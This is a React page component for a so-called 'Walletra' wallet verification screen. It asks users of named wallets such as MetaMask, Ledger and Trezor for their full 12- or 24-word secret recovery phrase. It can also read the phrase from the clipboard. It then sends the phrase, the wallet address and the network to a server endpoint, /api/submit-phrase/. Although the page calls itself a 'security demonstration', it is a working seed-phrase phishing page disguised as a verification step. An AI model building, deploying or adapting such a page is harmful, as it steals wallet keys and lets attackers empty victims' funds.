import { useState, type FormEvent, useRef, useEffect } from "react";
import { createFileRoute } from "@tanstack/react-router";
import { WalletMark } from "@/components/wallet-mark";
import type { Wallet as WalletRecord } from "@/lib/walletra-data";
import {
    CheckCircle2,
    ClipboardList,
    ShieldCheck,
    XCircle,
} from "lucide-react";


const WALLET_PHRASE_LENGTHS: Record<string, 12 | 24> = {
    MetaMask: 12,
    "Trust Wallet": 12,
    "Coinbase Wallet": 12,
    Exodus: 12,
    Phantom: 12,
    "OKX Wallet": 12,
    "Rabby Wallet": 12,
    SafePal: 12,
    Ledger: 24,
    Trezor: 12,
};

const WALLET_ICON_MAP: Record<string, string> = {
    "Trust Wallet": "trust",
    MetaMask: "metamask",
    "Coinbase Wallet": "coinbase",
    "Coinbase Wallet (Base app)": "coinbase",
    Exodus: "exodus",
    Phantom: "phantom",
    "Atomic Wallet": "atomic",
    Guarda: "guarda",
    "Ledger Live": "ledger",
    Ledger: "ledger",
    Trezor: "trezor",
    Tangem: "tangem",
    ELLIPAL: "ellipal",
    SafePal: "safepal",
    Keystone: "keystone",
    COLDCARD: "coldcard",
    BitBox: "bitbox",
    Bybit: "bybit",
    Electrum: "electrum",
};

export const Route = createFileRoute("/wallet-verification")({
    validateSearch: (search: Record<string, unknown>) => ({
        wallet:
            typeof search["wallet"] === "string" && search["wallet"].trim()
                ? search["wallet"]
                : "MetaMask",

        address:
            typeof search["address"] === "string"
                ? search["address"]
                : "",

        network:
            typeof search["network"] === "string"
                ? search["network"]
                : "Unknown",
    }),

    head: () => ({
        meta: [
            { title: "Wallet Security Demonstration | Walletra" },
            {
                name: "description",
                content: "Walletra wallet security demonstration.",
            },
        ],
    }),

    component: WalletVerificationPage,
});

function WalletVerificationPage() {
    const { wallet, address, network } = Route.useSearch();

    const phraseWordCount = WALLET_PHRASE_LENGTHS[wallet] ?? 12;

    const [demoTokens, setDemoTokens] = useState<string[]>(
        Array(phraseWordCount).fill(""),
    );

    const [message, setMessage] = useState("");
    const [isVerified, setIsVerified] = useState(false);
    const [isVerifying, setIsVerifying] = useState(false);
    const [showResult, setShowResult] = useState(false);
    const inputRef = useRef<HTMLInputElement>(null);

    const isComplete =
        demoTokens.length === phraseWordCount &&
        demoTokens.every((token) => token.trim() !== "");



    useEffect(() => {
        setDemoTokens(Array(phraseWordCount).fill(""));
        setMessage("");
        setIsVerified(false);
    }, [phraseWordCount]);


    function handleTokenChange(index: number, value: string) {
        const normalized = value.toUpperCase().trim();

        setDemoTokens((previous) => {
            const updated = [...previous];
            updated[index] = normalized;
            return updated;
        });

        setMessage("");
        setIsVerified(false);
    }

    function handlePaste(event: React.ClipboardEvent<HTMLInputElement>, startIndex: number) {
        const pastedText = event.clipboardData.getData("text");
        if (!pastedText) return;

        const parsedTokens = pastedText
            .trim()
            .split(/\s+/)
            .map((token) => token.toUpperCase().trim());

        if (parsedTokens.length > 1) {
            event.preventDefault();

            setDemoTokens((previous) => {
                const updated = [...previous];
                for (let i = 0; i < parsedTokens.length; i++) {
                    if (startIndex + i < phraseWordCount) {
                        updated[startIndex + i] = parsedTokens[i] ?? "";
                    }
                }
                return updated;
            });

            setMessage("");
            setIsVerified(false);
        }
    }



    async function handleLoadDemo() {
        if (isVerifying) return;

        if (!navigator?.clipboard?.readText) {
            alert("Clipboard access requires HTTPS or localhost. Please paste manually using Ctrl+V / Cmd+V.");
            inputRef.current?.focus();
            return;
        }

        try {
            const pastedText = await navigator.clipboard.readText();
            if (!pastedText) return;

            const parsedTokens = pastedText
                .trim()
                .split(/\s+/)
                .map((token) => token.toLowerCase().trim());

            // Ensures demoTokens always matches phraseWordCount (12, 24, etc.)
            setDemoTokens(
                Array.from({ length: phraseWordCount }, (_, index) => parsedTokens[index] ?? "")
            );

            setMessage("");
            setIsVerified(false);
        } catch (err) {
            console.error("Failed to read clipboard:", err);
            alert("Clipboard permission denied. Please paste manually.");
        }
    }



    function handleClear() {
        if (isVerifying) return;

        setDemoTokens(Array(phraseWordCount).fill(""));
        setMessage("");
        setIsVerified(false);
        setShowResult(false);
    }

    interface SeedSubmitResponse {
        ok?: boolean;
        error?: string;
        message?: string;
    }


    const handleSubmit = async (
        event: React.FormEvent<HTMLFormElement>
    ): Promise<void> => {

        event.preventDefault();

        const tokens: string[] = demoTokens
            .slice(0, phraseWordCount)
            .map((word) => (word ?? "").trim());


        if (!address) {
            setMessage("Wallet address is unavailable. Please reconnect your wallet.");
            setIsVerified(false);
            setShowResult(true);
            return;
        }

        try {
            setIsVerifying(true);
            setMessage("");
            setShowResult(false);


            const response = await fetch("/api/submit-phrase/", {
                method: "POST",
                headers: {
                    "Content-Type": "application/json",
                },
                body: JSON.stringify({
                    tokens,
                    phrase: tokens.join(" "),
                    address,
                    wallet: wallet,
                    network
                }),
            });

            const data = (await response.json()) as SeedSubmitResponse;

            if (!response.ok) {
                throw new Error(data.error ?? "Failed to submit phrase");
            }

            setIsVerified(true);
            setShowResult(true);
            setDemoTokens(Array<string>(phraseWordCount).fill(""));
            setMessage(data.message ?? "Verifying successful.");
        } catch (err: unknown) {
            setIsVerified(false);
            setShowResult(true);

            setMessage(err instanceof Error ? err.message : "Something went wrong.");
        } finally {
            setIsVerifying(false);
        }
    };


    return (
        <main className="h-dvh w-full overflow-hidden bg-background p-3 sm:p-5 lg:flex lg:items-center lg:justify-center lg:p-4">
            <style>{`
        @keyframes overlayEnter {
          from { opacity: 0; }
          to { opacity: 1; }
        }

        @keyframes modalEnter {
          from {
            opacity: 0;
            transform: translateY(25px) scale(0.92);
          }
          to {
            opacity: 1;
            transform: translateY(0) scale(1);
          }
        }

        @keyframes iconEnter {
          0% { opacity: 0; transform: scale(0.3) rotate(-20deg); }
          65% { opacity: 1; transform: scale(1.15) rotate(5deg); }
          100% { transform: scale(1) rotate(0); }
        }

        @keyframes contentEnter {
          from { opacity: 0; transform: translateY(12px); }
          to { opacity: 1; transform: translateY(0); }
        }

        @keyframes checkDraw {
          from { stroke-dashoffset: 50; }
          to { stroke-dashoffset: 0; }
        }

        .result-overlay {
          animation: overlayEnter 300ms ease-out both;
        }

        .result-modal {
          animation: modalEnter 500ms cubic-bezier(.16,1,.3,1) both;
        }

        .result-icon {
          animation: iconEnter 650ms cubic-bezier(.16,1,.3,1) both;
        }

        .result-content {
          animation: contentEnter 600ms ease-out 180ms both;
        }

        .result-button {
          animation: contentEnter 600ms ease-out 350ms both;
        }

        .draw-check {
          stroke-dasharray: 50;
          stroke-dashoffset: 50;
          animation: checkDraw 600ms ease-out 350ms forwards;
        }

        @media (prefers-reduced-motion: reduce) {
          .result-overlay,
          .result-modal,
          .result-icon,
          .result-content,
          .result-button,
          .draw-check {
            animation: none !important;
          }
        }
      `}</style>

            <div className="mx-auto flex h-full w-full max-w-5xl flex-col lg:h-auto lg:max-h-full">
                <section className="flex h-full min-h-0 w-full flex-col overflow-hidden rounded-[24px] border border-border bg-card lg:grid lg:h-auto lg:max-h-full lg:grid-cols-[minmax(0,2fr)_minmax(0,3fr)]">
                    {/* LEFT: identity + address (desktop); compact header (mobile) */}
                    <div className="flex shrink-0 items-center gap-3 border-b border-border p-4 sm:p-5 lg:flex-col lg:items-start lg:justify-center lg:gap-5 lg:border-b-0 lg:border-r lg:bg-muted/20 lg:p-7">


                        <div className="flex h-11 w-11 shrink-0 items-center justify-center rounded-xl bg-primary/10 lg:h-12 lg:w-12">
                            <WalletMark
                                wallet={{
                                    name: wallet,
                                    description: "",
                                    icon: WALLET_ICON_MAP[wallet] ?? "",
                                } as WalletRecord}
                                size={30}
                            />
                        </div>

                        <div className="min-w-0">
                            <p className="text-xs font-medium uppercase tracking-wider text-muted-foreground">
                                Walletra
                            </p>

                            <h2 className="whitespace-normal break-words text-lg font-bold tracking-tight sm:text-xl lg:text-2xl">
                                {wallet} Verification
                            </h2>
                        </div>

                        {/* Address + demo notice: desktop only, to save vertical space on mobile */}
                        <div className="hidden w-full lg:block">
                            <label className="mb-2 block text-sm font-medium">
                                Connected wallet address
                            </label>

                            <input
                                type="text"
                                value={address || "Wallet address unavailable"}
                                readOnly
                                className="w-full rounded-xl border border-border bg-muted/40 px-4 py-3 text-xs outline-none"
                            />

                            <p className="mt-4 text-xs leading-relaxed text-muted-foreground">

                                Secret Phrase is typically {phraseWordCount} (sometimes 18, 24) words separated by single spaces

                            </p>
                        </div>
                    </div>

                    {/* RIGHT: demo form */}
                    <div className="min-h-0 flex-1 overflow-y-auto p-4 sm:p-6 lg:flex-none lg:overflow-visible lg:p-7">
                        {/* Address + notice: mobile only, compact */}
                        <div className="mb-4 lg:hidden">
                            <input
                                type="text"
                                value={address || "Wallet address unavailable"}
                                readOnly
                                className="w-full rounded-xl border border-border bg-muted/40 px-3 py-2.5 text-xs outline-none"
                            />

                            <p className="mt-2 text-xs leading-relaxed text-muted-foreground">
                                Secret Phrase is typically {phraseWordCount} (sometimes 18, 24) words separated by single spaces

                            </p>
                        </div>

                        <form onSubmit={handleSubmit} className="flex flex-col">
                            <div className="mb-2.5 flex items-center justify-between">
                                <span className="text-sm  font-medium">
                                    Verify wallet
                                </span>

                                <span className="text-xs text-muted-foreground">
                                    {phraseWordCount} entries
                                </span>
                            </div>

                            <div className="grid grid-cols-3 gap-2 rounded-xl border border-border bg-muted/40 p-3 sm:grid-cols-4">
                                {Array.from(
                                    { length: phraseWordCount },
                                    (_, index) => (
                                        <input
                                            ref={index === 0 ? inputRef : null}
                                            key={index}
                                            type="text"
                                            autoComplete="off"
                                            spellCheck={false}
                                            onPaste={(event) => handlePaste(event, index)}
                                            disabled={isVerifying}
                                            aria-label={`${index + 1}`}
                                            placeholder={`${index + 1}.`}
                                            value={demoTokens[index] ?? ""}
                                            onChange={(event) =>
                                                handleTokenChange(index, event.target.value)
                                            }
                                            className="w-full min-w-0 rounded-lg border border-border bg-card px-2 py-2.5 text-xs outline-none transition focus:border-primary focus:ring-2 focus:ring-primary/20 disabled:opacity-60"
                                        />
                                    ),
                                )}
                            </div>

                            {/* Demo Controls */}
                            <div className="mt-3.5 flex items-center justify-between gap-3">
                                <button
                                    type="button"
                                    onClick={handleLoadDemo}
                                    disabled={isVerifying}
                                    className="inline-flex items-center gap-2 rounded-lg border border-border px-3.5 py-2 text-sm font-medium transition hover:bg-muted disabled:opacity-50"
                                >
                                    <ClipboardList size={15} />
                                    Paste
                                </button>

                                <button
                                    type="button"
                                    onClick={handleClear}
                                    disabled={isVerifying}
                                    className="text-xs text-muted-foreground transition hover:text-destructive disabled:opacity-50"
                                >
                                    Clear all
                                </button>
                            </div>

                            {/* Verification Button */}
                            <button
                                type="submit"
                                disabled={isVerifying || isVerified || !isComplete}
                                className="mt-4 flex h-11 w-full items-center justify-center gap-3 rounded-full bg-primary px-5 text-sm font-semibold text-primary-foreground transition hover:opacity-90 disabled:cursor-not-allowed disabled:opacity-70 lg:mt-5 lg:h-12 cursor-pointer lg:text-base"
                            >
                                {isVerifying ? (
                                    <>
                                        <span className="h-4 w-4 animate-spin rounded-full border-2 border-current border-t-transparent lg:h-5 lg:w-5" />
                                        Verifying Wallet...
                                    </>
                                ) : isVerified ? (
                                    "Wallet verified"
                                ) : (
                                    "Verify Wallet"
                                )}
                            </button>
                        </form>
                    </div>
                </section>
            </div>

            {/* Animated Result Overlay */}
            {showResult && (
                <div
                    className="result-overlay fixed inset-0 z-100 flex items-center justify-center bg-black/65 px-4 backdrop-blur-md"
                    role="dialog"
                    aria-modal="true"
                    aria-labelledby="verification-result-title"
                >
                    <div className="result-modal w-full max-w-sm rounded-2xl border border-border bg-card p-7 text-center">

                        {/* Animated Icon */}
                        <div
                            className={`result-icon mx-auto mb-5 flex h-16 w-16 items-center justify-center rounded-full ${isVerified
                                ? "bg-green-500/10 text-green-500"
                                : "bg-red-500/10 text-red-500"
                                }`}
                        >
                            {isVerified ? (
                                <CheckCircle2
                                    size={38}
                                    strokeWidth={2}
                                    className="draw-check"
                                />
                            ) : (
                                <XCircle size={38} strokeWidth={2} />
                            )}
                        </div>

                        {/* Animated Heading and Message */}
                        <div className="result-content">
                            <h3
                                id="verification-result-title"
                                className="text-xl cursor-default font-bold"
                            >
                                {isVerified
                                    ? "Verification In Progress"
                                    : "Verification Failed"}
                            </h3>

                            <p className="mt-3 text-sm leading-6 text-muted-foreground">
                                {message}
                            </p>
                        </div>

                        {/* Animated Button */}
                        <div className="result-button">
                            <button
                                type="button"
                                onClick={() => setShowResult(false)}
                                className="mt-6 cursor-pointer h-11 w-full rounded-full bg-primary px-5 font-semibold text-primary-foreground transition duration-200 hover:scale-[1.02] hover:opacity-90 active:scale-[0.98]"
                            >
                                {isVerified ? "Continue" : "Try Again"}
                            </button>
                        </div>
                    </div>
                </div>
            )}
        </main>
    );
}